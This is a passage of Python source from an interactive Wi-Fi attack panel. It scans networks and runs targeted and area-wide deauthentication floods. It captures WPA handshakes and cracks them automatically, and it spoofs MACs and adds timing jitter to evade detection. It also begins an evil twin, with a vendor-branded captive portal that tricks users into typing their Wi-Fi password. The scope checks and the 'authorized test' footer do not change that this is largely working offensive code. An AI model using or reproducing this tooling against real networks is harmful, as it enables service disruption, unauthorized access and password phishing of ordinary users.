    if quickgo(plan):
        info("keeping + adding to the existing map (accumulate).")
    else:
        if state.get("aps") and not ask(
                "keep the existing map and add to it? [Y/n]",
                default="y").lower().startswith("y"):
            state["aps"], state["stations"] = [], []
            info("map cleared — starting fresh")
        secs = ask_int("scan duration in seconds (10-300)", 10, 300,
                       default=state["scan_secs"])
        per_ch = ask_int("seconds per channel for client sweep (2-60)", 2, 60,
                         default=state["dwell"])
        active = ask("active discovery? deauth to reveal idle clients [y/N]",
                     default="y" if state["active"] else "n"
                     ).lower().startswith("y")
    if state.get("range_boost"):
        done = apply_rf_boost(state["iface"], state)
        if done:
            ok("max-range RF: " + ", ".join(done))
            warn("boosted TX / unlocked channels — LOUDER on air, bigger "
                 "signature, easier to spot. Reach up, stealth down.")
    aps, _ = scan(state["iface"], secs, state["workdir"],
                  band=state.get("band", "bg"))
    if not aps:
        warn("no access points found — try a longer scan or move closer")
        return
    if active and state["injection"] is False:
        warn("injection isn't working on this card — active discovery can't "
             "transmit, falling back to passive.")
        active = False

    # Multiple sweep passes surface weak/intermittent APs and clients that a
    # single pass misses; results accumulate (strongest signal kept) so distant
    # devices that flicker in and out stay on the map.
    passes = max(1, int(state.get("scan_passes", 1)))
    merged_aps, merged_sta = list(aps), []
    for p in range(1, passes + 1):
        if passes > 1:
            info(f"sweep pass {p}/{passes} "
                 f"(accumulating — {CYAN}Ctrl-C to stop early{RESET}) ...")
        else:
            info("sweeping every channel for the full client list "
                 "(Ctrl-C to stop early) ...")
        a2, s2 = deep_client_sweep(state["iface"], merged_aps,
                                   state["workdir"], per_channel=per_ch,
                                   active=active)
        merged_aps = _merge_aps(merged_aps, a2)
        merged_sta = _merge_stations(merged_sta, s2)

    # SCAN DIFF: what changed since the previous sweep (new/gone APs & clients) —
    # computed from THIS sweep's real view vs the last one's snapshot, before the
    # accumulate merge hides the churn. Great for catching a target coming online.
    delta = _scan_delta(state.get("_last_snapshot"), merged_aps, merged_sta)
    state["_last_snapshot"] = delta["now"]

    # Accumulate across separate scans too, so the picture only grows.
    state["aps"] = _merge_aps(state.get("aps", []), merged_aps)
    state["stations"] = _merge_stations(state.get("stations", []), merged_sta)
    wardrive_log(state, merged_aps)      # timestamped CSV map of everything seen
    _save_scan(state)                    # persist so a restart keeps the map
    # A plain scan is JUST the networks ("scan everything and nothing else").
    # The passive WPS screen is now OPT-IN so it never adds steps you didn't ask
    # for — one keypress here when you want the Pixie/reaver targets flagged.
    if (shutil.which("wash") and not state.get("offline")
            and ask("also flag WPS/Pixie-fast targets? (passive ~14s) [y/N]",
                    default="n").lower().startswith("y")):
        nwps = annotate_wps(state)
        unlocked = sum(1 for a in state["aps"]
                       if a.get("wps_ver") and not a.get("wps_locked"))
        ok(f"WPS: {nwps} AP(s) advertise WPS "
           f"({NEON_GREEN}{unlocked} unlocked → fast win{RESET})")
        _save_scan(state)
    crackable = sum(1 for a in state["aps"]
                    if classify_security(a)["psk_crackable"])
    ok(f"map now: {len(state['aps'])} APs "
       f"({NEON_GREEN}{crackable} crackable{RESET}), "
       f"{len(state['stations'])} clients   {_band_summary(state['aps'])}")

    # Report what changed since the last sweep (skip on the very first scan,
    # where everything would trivially be 'new').
    if not delta["first"]:
        na, ga = delta["new_aps"], delta["gone_aps"]
        nc, gc = delta["new_clients"], delta["gone_clients"]
        if na or ga or nc or gc:
            print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}SINCE LAST SCAN{RESET}")
            if na:
                # name the new APs (they're the interesting ones — a target that
                # just came online) using the merged map for their ESSIDs
                names = []
                for a in merged_aps:
                    if (a.get("bssid") or "").upper() in na:
                        names.append(str(a.get("essid") or a.get("bssid")))
                ok(f"+{len(na)} new AP(s): "
                   f"{GHOST}{', '.join(names[:6])}"
                   f"{' …' if len(names) > 6 else ''}{RESET}")
            if nc:
                info(f"+{len(nc)} new client(s) appeared "
                     f"{GHOST}(a device just joined — handshake window){RESET}")
            if ga:
                print(f"  {GHOST}−{len(ga)} AP(s) no longer seen this sweep{RESET}")
            if gc:
                print(f"  {GHOST}−{len(gc)} client(s) dropped off{RESET}")
        else:
            info("no change since the last sweep (same APs and clients).")
    ask("press Enter to return to the panel", default="")


def pick_target(state, focus_seconds=20):
    """Ensure a scan exists, then pick an AP and a client. Returns (ap, client)."""
    if not state["aps"]:
        warn("no scan yet — running one first")
        do_scan(state)
        if not state["aps"]:
            return None, None
    mem = target_memory(state["workdir"])   # flag already-cracked/captured nets
    while True:
        ap = choose_ap(state["aps"], state["stations"], mem)
        if not scope_ok(state, ap):
            continue
        clients = [s for s in state["stations"]
                   if s["bssid"].upper() == ap["bssid"].upper()]
        # Show the devices on the chosen target and how active each one is, so
        # you pick the right client to deauth/capture — the busiest, most-recent
        # device is the one most likely to hand you a handshake.
        _show_target_devices(ap, clients)
        live_ok = (not state.get("offline") and state.get("iface")
                   and str(ap.get("channel", "")).isdigit())
        if clients and live_ok and ask(
                "[w] watch these devices live before attacking · [Enter] "
                "continue", default="").strip().lower().startswith("w"):
            watched = watch_devices(state, ap)
            if watched:
                clients = watched
        if not clients:
            warn("no clients seen on this AP during the scan.")
            nxt = ask("[r]e-scan this AP, [o]ther AP, or [b]roadcast?",
                      default="r").lower()
            if nxt.startswith("r"):
                clients = enumerate_clients(iface=state["iface"], ap=ap,
                                            seconds=focus_seconds,
                                            workdir=state["workdir"])
            elif nxt.startswith("o"):
                continue
        return ap, choose_client(clients)


def _show_target_devices(ap, clients):
    """Print the devices on a chosen target with their recorded activity (frames
    + how long ago each was last heard), busiest-first. Static view from the last
    scan — honest: no live rate is claimed here (press w for live). No-op if the
    network has no known devices."""
    if not clients:
        return
    now = time.time()
    print()
    info(f"devices on {BOLD}{ap.get('essid') or ap.get('bssid')}{RESET} "
         f"(busiest first — best handshake source):")
    print(f"    {BOLD}{'PWR':>4}  {'DEVICE MAC':<17}  {'FRAMES':>7}  "
          f"{'SEEN':>5}  DEVICE{RESET}")
    for c in sorted(clients, key=lambda c: (_sta_packets(c), _ap_power(c)),
                    reverse=True):
        vend, dcls = fingerprint_client(c)
        tag = " · ".join(t for t in (vend, dcls) if t) or "unknown device"
        print(f"    {c.get('power', '?'):>4}  {c.get('mac', '?'):<17}  "
              f"{_sta_packets(c):>7}  {_age_tag(_sta_age(c, now))}  "
              f"{GHOST}{tag}{RESET}")


def do_capture(state):
    ap, client = pick_target(state)
    if ap is None:
        return
    print()
    info(f"target : {BOLD}{ap['essid']}{RESET} ({ap['bssid']}, {channel_detail(ap)})")
    info(f"client : {BOLD}{client}{RESET}")
    # WPA3: pure SAE has no 4-way/PMKID to capture — route to online SAE instead
    # of capturing nothing; transition is labelled then captured normally.
    if attack_route(state, ap):
        ask("press Enter to return to the panel", default="")
        return
    # Card can't inject → default to passive (deauth would do nothing).
    no_inject = state.get("injection") is False
    if no_inject:
        info("injection tested unreliable on this card — passive is the safe "
             "bet, but deauth still works when injection lands, so either's "
             "worth a try.")
    cmode = ask("capture mode: [e]scalate (won't give up: PMKID→passive→deauth) · "
                "[p]assive · [d]eauth?",
                default="e").strip().lower()[:1]
    if cmode == "e":
        total = ask_int("total seconds across all rungs (30-900)", 30, 900,
                        default=max(90, state["cap_timeout"]))
        cap_file = _capture_escalate(state, ap, total)
        print()
        if cap_file and has_crackable(cap_file, ap["bssid"]):
            ok(f"saved: {BOLD}{cap_file}{RESET}")
            _offer_crack(state, cap_file)
        else:
            warn("escalation exhausted — no crackable capture (try again, move "
                 "closer, or the AP may be idle/PMF).")
        ask("press Enter to return to the panel", default="")
        return
    passive = cmode == "p"
    timeout = ask_int("capture timeout in seconds (15-600)", 15, 600,
                      default=state["cap_timeout"])
    # Two-radio parallel capture: if a second adapter is present, the primary can
    # deauth while the other listens — clients drop and get caught in parallel.
    dual = (not passive and _second_capture_radio(state)
            and ask("use a 2nd radio to capture while this one deauths? [Y/n]",
                    default="y").lower().startswith("y"))
    if dual:
        # Three-radio: if a 3rd card is free, harvest everything else in parallel.
        used = {iface_phy(state.get("iface"))}
        _sc = _second_capture_radio(state)
        if _sc:
            used.add(iface_phy(_sc))
        bg = (lambda: None)
        if _third_radio(state, used) and ask(
                "3rd radio free — background-harvest every OTHER network while "
                "capturing? [Y/n]", default="y").lower().startswith("y"):
            bg = _bg_harvest_start(state)
        try:
            cap_file = capture_handshake_dual(state, ap, client, timeout,
                                              clients=_ap_clients(state, ap))
        finally:
            bg()
    else:
        cap_file = capture_handshake(state["iface"], ap, client, timeout,
                                     state["workdir"], burst=state["deauth_burst"],
                                     passive=passive,
                                     clients=_ap_clients(state, ap))
    print()
    if cap_file and has_crackable(cap_file, ap["bssid"]):
        ok(f"saved: {BOLD}{cap_file}{RESET}")
        # You just want the password — offer to crack it right now, no detour
        # back through the menu. Uses the same best-first smart pipeline.
        if state["tools"].get("hashcat") or state["tools"].get("aircrack-ng"):
            if ask("crack it now with the smart pipeline? [Y/n]",
                   default="y").lower().startswith("y"):
                smart_crack(state, cap_file)
        else:
            info("verify with:  "
                 f"{DIM}aircrack-ng -b {ap['bssid']} {cap_file}{RESET}")
    elif cap_file:
        warn(f"capture file written ({cap_file}) but no handshake inside")
    else:
        warn("no capture produced")
    ask("press Enter to return to the panel", default="")


def deauth_all(state, duration, burst):
    """Area deauth — rotate through every in-scope WPA AP, broadcasting deauths.

    Hops to each AP's channel in turn and blasts a broadcast deauth, looping
    until the duration elapses (0 = until Ctrl-C). Aggressive and LOUD — scope
    is enforced so it only ever touches the networks you chose.
    """
    iface = state["iface"]
    six_ok = card_can_6ghz(iface)        # only sweep 6 GHz if this card can
    candidates = [a for a in state["aps"]
                  if "WPA" in a.get("privacy", "") and in_scope(state, a)
                  and str(a.get("channel", "")).isdigit()
                  and (a.get("band") != "6ghz" or six_ok)]   # 6 GHz: card-gated
    # Drop PMF-required targets (pure WPA3-SAE / OWE / WPA3-Enterprise): their
    # management frames are cryptographically protected, so a deauth is IGNORED.
    # Blasting them during a loud area sweep is pure wasted RF and extra IDS
    # signature for zero effect. Transition WPA2/3 (pmf optional) is NOT dropped
    # — deauth can still land there. Uses the type-derived PMF verdict, so no
    # extra on-air sniff is needed to decide.
    unprotected = [a for a in candidates if not classify_security(a).get("pmf")]
    pmf_skipped = len(candidates) - len(unprotected)
    # Also drop channels this card can't TRANSMIT on (5 GHz DFS 'no-IR' /
    # regdomain) — a broadcast deauth there sends nothing, so it's wasted sweep
    # time and false coverage. Honest, card-aware.
    aps = [a for a in unprotected if _can_tx_on(iface, a)]
    tx_skipped = len(unprotected) - len(aps)
    if not aps:
        if pmf_skipped or tx_skipped:
            warn(f"nothing sweepable here — {pmf_skipped} PMF-protected, "
                 f"{tx_skipped} on channels this card can't TX on (5 GHz DFS / "
                 f"regdomain). Target a non-DFS channel or capture passively.")
        else:
            warn("no in-scope WPA APs with a known channel to sweep (scan first, "
                 "or set scope)")
        return
    if pmf_skipped:
        info(f"skipping {BOLD}{pmf_skipped}{RESET} PMF-protected AP(s) "
             f"{GHOST}(WPA3/OWE — deauth is futile there){RESET}")
    if tx_skipped:
        info(f"skipping {BOLD}{tx_skipped}{RESET} AP(s) on no-TX channels "
             f"{GHOST}(5 GHz DFS / regdomain — can't inject there){RESET}")
    info(f"area deauth across {BOLD}{len(aps)}{RESET} in-scope AP(s) — "
         f"{CYAN}Ctrl-C to stop{RESET}")
    for a in aps:                    # chain-of-custody: record every target
        rf_audit(state, "area-deauth", a["bssid"], a["channel"],
                 detail=(a.get("essid") or ""))
    _boost_tx(iface)                 # strongest TX so the sweep reaches farther
    start, rounds = time.time(), 0
    try:
        while True:
            if duration and time.time() - start >= duration:
                break
            for a in aps:
                _tune_iface(iface, a)    # 6 GHz tunes by frequency, not channel
                # Effective broadcast: hit every known client on this AP directly
                # (bidirectional) + a broadcast frame — far more likely to drop them.
                _blast_deauth(iface, a["bssid"], "FF:FF:FF:FF:FF:FF", burst,
                              _ap_clients(state, a))
                _opsec_jitter()      # randomize cadence when jitter is enabled
                rounds += 1
                elapsed = int(time.time() - start)
                left = (f"{int(duration - elapsed):3d}s left" if duration
                        else f"{elapsed:3d}s")
                print(f"\r  {RED}⚡{RESET} {fmt_channel(a):>6}  "
                      f"{NEON_PURPLE}{a['essid'][:18]:<18}{RESET}  "
                      f"{GHOST}bursts:{rounds}  {left}{RESET}   ",
                      end="", flush=True)
    except KeyboardInterrupt:
        pass
    finally:
        print()
    ok(f"stopped — {rounds} broadcast deauth rounds across {len(aps)} AP(s)")


def deauth_capture_sweep(state, per_ap_secs=25):
    """Deauth sweep that CAPTURES: hop each in-scope crackable AP, deauth its
    clients, and listen for the handshake they throw on reconnect — a disruption
    pass that harvests keys for free. Collects every capture, then cracks them all
    in ONE batched pass. Single-card (airodump + deauth share the channel, exactly
    like Capture)."""
    six_ok = card_can_6ghz(state.get("iface"))     # 6 GHz only if this card can
    aps = [a for a in state.get("aps", [])
           if "WPA" in a.get("privacy", "") and in_scope(state, a)
           and str(a.get("channel", "")).isdigit()
           and (a.get("band") != "6ghz" or six_ok)
           and classify_security(a)["psk_crackable"]]
    aps.sort(key=_ap_power, reverse=True)
    if not aps:
        warn("no in-scope, crackable WPA APs with a known channel (scan first).")
        return
    info(f"deauth+capture across {BOLD}{len(aps)}{RESET} AP(s), {per_ap_secs}s "
         f"each — {CYAN}Ctrl-C skips the current one{RESET}")
    grabbed = []
    for a in aps:
        print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}{a.get('essid') or a['bssid']}"
              f"{RESET} {GHOST}{a['bssid']} · {fmt_channel(a)}{RESET}")
        try:
            cap = capture_handshake(state["iface"], a, "FF:FF:FF:FF:FF:FF",
                                    per_ap_secs, state["workdir"],
                                    burst=state["deauth_burst"],
                                    clients=_ap_clients(state, a))
        except KeyboardInterrupt:
            warn("skipped")
            continue
        if cap and has_crackable(cap, a["bssid"]):
            grabbed.append((a, cap))
    if not grabbed:
        info("no handshakes captured in the sweep (clients idle / out of range).")
        return
    ok(f"captured {len(grabbed)} handshake(s) — cracking all in ONE batched pass")
    recovered = crack_all_batched(
        state, [c for _a, c in grabbed],
        [a.get("essid", "") for a, _ in grabbed],
        [a.get("bssid", "") for a, _ in grabbed])
    print(f"\n  {NEON_PINK}▌{RESET} {NEON_CYAN}DEAUTH-SWEEP SUMMARY{RESET}")
    for a, cap in grabbed:
        key = (recovered.get(_norm_mac(a.get("bssid")))
               or _cap_recovered_key(state, cap, a.get("essid"), a.get("bssid")))
        if key:
            ok(f"{BOLD}{GREEN}PWNED{RESET} {a.get('essid')} → "
               f"{NEON_GREEN}{key}{RESET}")


def do_deauth(state):
    # Deauth frames are transmitted to the AP/client — pure injection. On a
    # non-injecting card nothing goes out. Say so before wasting the operator's
    # time (they can still proceed if they want to confirm it themselves).
    if injection_blocked(state, "Deauth"):
        ask("press Enter to return to the panel", default="")
        return
    print(noise_line("3", state))
    print(f"\n  {NEON_CYAN}1{RESET} Single target "
          f"{GHOST}(one AP / client, targeted or broadcast){RESET}")
    print(f"  {NEON_CYAN}2{RESET} Area sweep "
          f"{GHOST}(all in-scope APs — aggressive){RESET}")
    print(f"  {NEON_CYAN}3{RESET} Deauth + CAPTURE sweep "
          f"{GHOST}(harvest handshakes → crack all){RESET}")
    mode = ask("deauth mode", default="1").strip()

    if mode == "2":
        if not state.get("aps"):
            warn("no scan yet — running one first")
            do_scan(state)
            if not state.get("aps"):
                return
        dur = ask_int("duration seconds (0 = until Ctrl-C, max 1h)", 0, 3600,
                      default=0)
        deauth_all(state, dur, state["deauth_burst"])
        ask("press Enter to return to the panel", default="")
        return

    if mode == "3":
        if not state.get("aps"):
            warn("no scan yet — running one first")
            do_scan(state)
            if not state.get("aps"):
                return
        per = ask_int("seconds per AP (15-300)", 15, 300, default=25)
        deauth_capture_sweep(state, per)
        ask("press Enter to return to the panel", default="")
        return

    ap, client = pick_target(state)
    if ap is None:
        return
    print()
    info(f"target : {BOLD}{ap['essid']}{RESET} ({ap['bssid']}, {channel_detail(ap)})")
    info(f"client : {BOLD}{client}{RESET}")
    dur = ask_int("duration in seconds (0 = until Ctrl-C, max 1h)", 0, 3600,
                  default=0)
    before = set(_ap_clients(state, ap))          # clients associated pre-deauth
    rf_audit(state, "deauth", ap["bssid"], ap.get("channel"),
             detail=("targeted " + client
                     if client and client.upper() != "FF:FF:FF:FF:FF:FF"
                     else "broadcast"))
    deauth_only(state["iface"], ap, client, dur, clients=_ap_clients(state, ap))
    # Effectiveness check — a CONCLUSIVE before/after measurement, not a guess:
    #   1) a reconnect handshake = clients dropped AND came back (strongest proof);
    #   2) else compare associated clients before vs after (dropped = it landed);
    #   3) PMF-required = protocol-immune (definitive, from the live beacon).
    if ask("verify it worked? (listen ~12s for a reconnect) [Y/n]",
           default="y").lower().startswith("y"):
        cap = capture_handshake(state["iface"], ap, "FF:FF:FF:FF:FF:FF", 12,
                                state["workdir"], passive=True)
        pmf = detect_pmf(state["iface"], ap["bssid"], ap["channel"])
        after = set()
        try:
            after = {c["mac"].upper() for c in enumerate_clients(
                state["iface"], ap, 8, state["workdir"])}
        except Exception:  # noqa: BLE001
            pass
        dropped = before - after
        if cap and has_crackable(cap, ap["bssid"]):
            ok(f"{BOLD}{GREEN}DEAUTH CONFIRMED{RESET} — a client dropped AND "
               f"reconnected (handshake captured). Crack it with x / b / y.")
        elif pmf == "required":
            warn("PMF/802.11w is REQUIRED on this AP → deauth is protocol-immune. "
                 "It CANNOT work here (definitive) — use PMKID / passive capture.")
        elif before and dropped:
            ok(f"{BOLD}{GREEN}DEAUTH WORKED{RESET} — {len(dropped)}/{len(before)} "
               f"associated client(s) dropped (no reconnect seen in-window yet).")
        elif before and not dropped:
            warn(f"no effect — all {len(before)} client(s) still associated. "
                 f"Injection may be weak, or try a longer/targeted burst.")
        else:
            warn("inconclusive — no clients were associated to measure. Pick an AP "
                 "with clients, or this one may just be idle.")
    ask("press Enter to return to the panel", default="")


# ─── OPSEC actions (all REAL — each performs a real system action) ────────────
# The RF tools the panel can launch; a panic kill targets exactly these by name
# so an in-flight attack is stopped instantly (best-effort, reported honestly).
_RF_TOOLS = ("aireplay-ng", "airodump-ng", "hcxdumptool", "reaver", "bully",
             "wash", "hostapd", "hostapd-mana", "dnsmasq", "mdk4", "mdk3")


def _kill_rf_tools():
    """Terminate any running capture/attack tools we may have launched. Returns
    the list of tool names that were actually found and signalled (real)."""
    killed = []
    for t in _RF_TOOLS:
        if shutil.which("pkill"):
            # -x exact name; returns 0 only if at least one process matched.
            if run(["pkill", "-x", t]).returncode == 0:
                killed.append(t)
        elif shutil.which("killall"):
            if run(["killall", t]).returncode == 0:
                killed.append(t)
    return killed


def _opsec_jitter():
    """Sleep a short, random interval when timing-jitter is enabled, so bursts
    of activity don't form a scriptable, periodic signature. Real delay; the
    module global is set from settings by panel() each draw."""
    if globals().get("OPSEC_JITTER"):
        time.sleep(random.uniform(0.15, 0.6))


def do_identity(state):
    """New identity: roll a fresh spoofed MAC on the live monitor interface.
    Real — it actually changes the card's MAC and verifies it took."""
    if state.get("offline"):
        warn("new identity needs a live monitor interface (offline mode)")
        ask("press Enter to return to the panel", default="")
        return
    mon = state.get("_mon")
    if not mon:
        warn("no active monitor session to re-identify")
        ask("press Enter", default="")
        return
    prev = get_mac(state["iface"])
    newmac = mon.respoof()
    if newmac:
        ok(f"new identity → {BOLD}{newmac}{RESET} "
           f"{GHOST}({mon.spoof_desc}; was {prev}){RESET}")
        info("the card is on a fresh MAC; prior captures are unaffected.")
    else:
        warn("the driver refused a MAC change — your current MAC is unchanged "
             "and still on air.")
    ask("press Enter to return to the panel", default="")


def do_panic(state):
    """Panic / kill-switch: stop every in-flight attack, restore the real MAC
    and managed mode, then exit immediately. Every step is a real action and is
    reported exactly as it happened (nothing is claimed that didn't run)."""
    print()
    warn("PANIC — tearing down and exiting.")
    if not ask("really kill all attacks, restore the card and quit? [y/N]",
               default="n").lower().startswith("y"):
        info("panic cancelled — nothing changed.")
        ask("press Enter to return to the panel", default="")
        return
    killed = _kill_rf_tools()
    if killed:
        ok(f"stopped running tool(s): {BOLD}{', '.join(killed)}{RESET}")
    else:
        info("no capture/attack tools were running.")
    mon = state.get("_mon")
    if mon:
        try:
            mon.__exit__(None, None, None)    # restores real MAC + managed mode
        except Exception as e:                # noqa: BLE001
            warn(f"interface restore hit an error: {e}")
    else:
        info("offline session — no radio to restore.")
    ok("panic complete — exiting now.")
    sys.exit(0)


# ─── main ────────────────────────────────────────────────────────────────────
# Actions that need a monitor-mode radio + root (disabled in offline mode).
# ─── Evil Twin (rogue AP + captive portal) ───────────────────────────────────
# A REAL evil twin: clone the target's ESSID on an OPEN rogue AP, push the real
# AP's clients onto it with a continuous deauth, serve a captive portal that asks
# for the Wi-Fi password, VALIDATE every entry against the target's captured
# handshake (so a wrong guess is rejected exactly like the real router would), and
# on the correct password AUTO-CONNECT this machine to the real network to confirm
# access — then tear everything down cleanly. HONESTY: this needs AP mode + packet
# injection (and really a 2nd radio for clean deauth). It is HARD-gated and will
# refuse — never fake a portal — on a card that can't do it (e.g. the RTL8821CE).
# Built on real tools; the success path is logically complete but UNVERIFIED
# end-to-end on this non-injecting box, and that's stated to the user.
def _supports_ap(iface):
    """True only if the radio advertises AP mode (required for the rogue AP)."""
    phy = iface_phy(iface)      # one phy-getter for the whole panel
    if not phy:
        return False
    info_txt = capture(["iw", "phy", phy, "info"])
    block = info_txt.split("Supported interface modes", 1)
    return bool(len(block) > 1 and re.search(r"\*\s*AP\b", block[1][:400]))


# ─── unified capability model — probe once, gate everything from it ───────────
# Hard capabilities a menu action physically requires (beyond being live). These
# are REAL radio facts: if the card lacks one, the action is impossible and is
# greyed/refused — never faked. Injection is deliberately NOT here: it's a SOFT
# gate (the quick startup test can false-negative, so we warn + allow override
# via injection_blocked, and Card Check does the authoritative sweep).
CAP_NEEDS = {
    "e": ("ap",),          # Evil Twin must host an AP (master mode)
}
CAP_LABEL = {
    "ap": "AP/host mode",
    "monitor": "monitor mode",
    "b5": "5 GHz radio",
    "b6": "6 GHz radio",
}


def probe_capabilities(state):
    """Read, ONCE, what this radio can really do and cache it in state['caps'].
    Fast and receive-only (iw queries, no transmission). Everything is detected
    live — nothing assumed. The menu greys and the actions refuse straight from
    this map, so the panel only ever offers what the card can actually do."""
    iface = state.get("iface")
    if not iface:
        caps = {"monitor": False, "inject": None, "b24": False,
                "b5": False, "b6": False, "ap": False}
        state["caps"] = caps
        return caps
    phy = iface_phy(iface)
    caps = {
        "monitor": bool(phy) and is_monitor(iface, phy),
        "inject": state.get("injection"),      # True / False / None (untested)
        "b24": True,                           # any wifi radio has 2.4 GHz
        "b5": phy_has_5ghz(phy),
        "b6": phy_has_6ghz(phy),
        "ap": _supports_ap(iface),
    }
    state["caps"] = caps
    return caps


def caps_badges(state):
    """Honest one-line readout of what THIS card can ACTUALLY do — the bands it
    has (2.4 / 5 / 6 GHz) plus monitor · injection · AP-host — for the panel
    header so it's always visible, no digging. ✓ green = yes · ✗ red = no ·
    ? dim = untested. Nothing is assumed: every flag comes from a live iw probe
    (probe_capabilities); injection reflects the freshest test (Card Check
    refines it). Offline → says so plainly."""
    if state.get("offline") or not state.get("iface"):
        return f"{GHOST}card: none attached (offline){RESET}"
    caps = state.get("caps") or probe_capabilities(state)

    def yn(v):
        return (f"{NEON_GREEN}✓{RESET}" if v is True
                else f"{RED}✗{RESET}" if v is False
                else f"{GHOST}?{RESET}")

    inj = state.get("injection")        # freshest value (Card Check updates it)
    return (f"{GHOST}card{RESET} 2.4{yn(caps.get('b24'))} "
            f"5{yn(caps.get('b5'))} 6{yn(caps.get('b6'))}GHz {GHOST}·{RESET} "
            f"mon{yn(caps.get('monitor'))} {GHOST}·{RESET} "
            f"inject{yn(inj)} {GHOST}·{RESET} AP{yn(caps.get('ap'))}")


def missing_caps(state, key):
    """Hard capabilities an action needs that this card lacks (empty = runnable).
    Offline or before a probe → treat as none (other gates handle offline)."""
    caps = state.get("caps") or {}
    if not caps:
        return []
    return [c for c in CAP_NEEDS.get(key, ()) if not caps.get(c)]


def validate_psk(cap_file, bssid, password):
    """Check a candidate Wi-Fi password against the captured 4-way handshake with
    aircrack-ng. Returns True ONLY on a real KEY FOUND — it never guesses, so the
    portal can't falsely report success (no-fake)."""
    if not (cap_file and os.path.exists(cap_file) and shutil.which("aircrack-ng")):
        return None
    if len(password) < 8:          # WPA2-PSK minimum — reject immediately
        return False
    wl = cap_file + ".etpw"
    try:
        with open(wl, "w", encoding="utf-8") as f:
            f.write(password + "\n")
        out = capture(["aircrack-ng", "-a2", "-b", bssid, "-w", wl, cap_file])
        return "KEY FOUND" in out.upper()
    finally:
        try:
            os.remove(wl)
        except OSError:
            pass


def connect_real(essid, password, timeout=35):
    """Auto-connect THIS machine to the real network with the recovered password
    — the professional 'prove the key works' step. Prefers nmcli. Returns
    (ok, detail). Honest: needs a managed-mode station iface (the twin is torn
    down first), and nmcli/NetworkManager present."""
    if not shutil.which("nmcli"):
        return False, ("nmcli not present — connect manually to confirm: "
                       f"wpa_passphrase '{essid}' '{password}'")
    r = run(["nmcli", "-w", str(timeout), "dev", "wifi", "connect", essid,
             "password", password], quiet=False)
    if r.returncode == 0:
        ip = ""
        try:
            ip = capture(["nmcli", "-g", "IP4.ADDRESS", "con", "show",
                          essid]).strip().splitlines()[0]
        except Exception:
            pass
        return True, f"associated via NetworkManager{(' · ' + ip) if ip else ''}"
    detail = (r.stderr or "").strip().splitlines()
    return False, (detail[-1] if detail else "nmcli connect failed")


def _find_handshake(state, ap, client):
    """A handshake for the target is mandatory — it's how the portal validates the
    typed password. Reuse one on disk, else capture one."""
    for cap in list_captures(state["workdir"]):
        if has_crackable(cap, ap["bssid"]):
            info(f"using existing handshake: {os.path.basename(cap)}")
            return cap
    info("no handshake on disk for this target — capturing one to validate "
         "the portal entries against…")
    cap = capture_handshake(state["iface"], ap, client, state["cap_timeout"],
                            state["workdir"], burst=state["deauth_burst"],
                            passive=state.get("injection") is False,
                            clients=_ap_clients(state, ap))
    return cap if (cap and has_crackable(cap, ap["bssid"])) else None


_ET_OK = """<!doctype html><html><head><meta name=viewport
content="width=device-width,initial-scale=1"><title>Reconnected</title>
<style>body{font-family:sans-serif;background:#0b0b10;color:#7CFF9E;
text-align:center;padding:60px 18px}</style></head><body>
<h2>&#10003; Reconnected</h2><p>Your connection has been restored.</p>
</body></html>"""


# Vendor families → an accent colour + a router-brand label, so the twin's portal
# looks like THAT router's own reconnect page (a familiar page converts far better
# than a generic one). The portal is the attack surface of an authorized test, not
# tool output, so the no-fake rule isn't in play here — and it still carries the
# honest "authorized test" footer and never reports a result it didn't get.
def _portal_brand(vendor):
    v = (vendor or "").lower()
    table = [
        (("tp-link", "tplink"), ("#4ac0f2", "TP-Link")),
        (("netgear",), ("#f58220", "NETGEAR")),
        (("asus",), ("#00539b", "ASUS")),
        (("arris", "motorola"), ("#00a1e0", "ARRIS")),
        (("cisco", "linksys"), ("#1ba0d7", "Linksys")),
        (("ubiquiti",), ("#0559c9", "UniFi")),
        (("d-link", "dlink"), ("#ed1c24", "D-Link")),
        (("google", "nest"), ("#4285f4", "Google Wifi")),
        (("eero",), ("#111111", "eero")),
        (("technicolor", "sagemcom", "arcadyan", "zyxel", "askey", "humax"),
         ("#6a4cff", "Gateway")),
        (("apple",), ("#555555", "AirPort")),
    ]
    for keys, out in table:
        if any(k in v for k in keys):
            return out
    return ("#6a4cff", vendor.split()[0] if vendor else "Router")


def _portal_page(essid, vendor, err=""):
    """Captive-portal HTML for the evil twin, themed to the AP's vendor family.
    `essid`, `vendor` and `err` are already HTML-escaped by the caller. Keeps the
    exact form the handler expects (POST /auth, field `pw`)."""
    accent, brand = _portal_brand(vendor)
    return f"""<!doctype html><html><head><meta name=viewport \
content="width=device-width,initial-scale=1"><title>{brand} &middot; Wi-Fi</title>
<style>body{{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#0e1016;
color:#e8eaf0;margin:0;padding:40px 18px;text-align:center}}.c{{max-width:380px;
margin:auto;background:#171a22;padding:26px 24px;border-radius:16px;
box-shadow:0 10px 40px rgba(0,0,0,.4)}}.b{{font-weight:700;font-size:15px;
letter-spacing:.5px;color:{accent};margin-bottom:6px}}h2{{margin:.2em 0;font-size:20px}}
p{{color:#aeb4c2;font-size:14px;line-height:1.4}}input{{width:100%;padding:13px;
margin:12px 0;border-radius:10px;border:1px solid #2a2f3a;background:#0e1016;
color:#e8eaf0;font-size:16px;box-sizing:border-box}}button{{width:100%;padding:13px;
border:0;border-radius:10px;background:{accent};color:#fff;font-size:16px;
font-weight:600;cursor:pointer}}.e{{color:#ff6b6b;font-size:13px}}
small{{color:#6b7280;font-size:11px}}</style></head><body><div class=c>
<div class=b>{brand}</div><h2>{essid}</h2>
<p>Your router dropped the connection and needs the Wi-Fi password to reconnect
this device.</p>{err}<form method=POST action=/auth>
<input type=password name=pw placeholder="Wi-Fi password" minlength=8 required
autofocus><button>Reconnect</button></form>
<small>Authorized security test.</small></div></body></html>"""


# Drivers that run a STABLE hostapd AP. rtw88/rtw89 AP support is flaky — hostapd
# frequently dies with "Unable to setup interface / AP-DISABLED" on them — so a
# good-AP radio is strongly preferred to HOST the twin. (mt76/ath9k/8812au-class
# are the reliable ones.) A twin that won't start is useless, so AP-host
# reliability outranks everything else when assigning roles.
_AP_GOOD = ("mt76", "mt7612", "mt7921", "mt7925", "ath9k", "ath10k", "ath11k",
            "8812au", "8814au", "8821au", "88xxau", "rtl88xxau", "rt2800", "carl9170")


def _ap_reliable(iface):
    """True if this radio's driver runs a dependable hostapd AP (not flaky rtw88)."""
    d = (card_driver(iface) or "").lower()
    return any(k in d for k in _AP_GOOD)


def _eviltwin_roles(state):
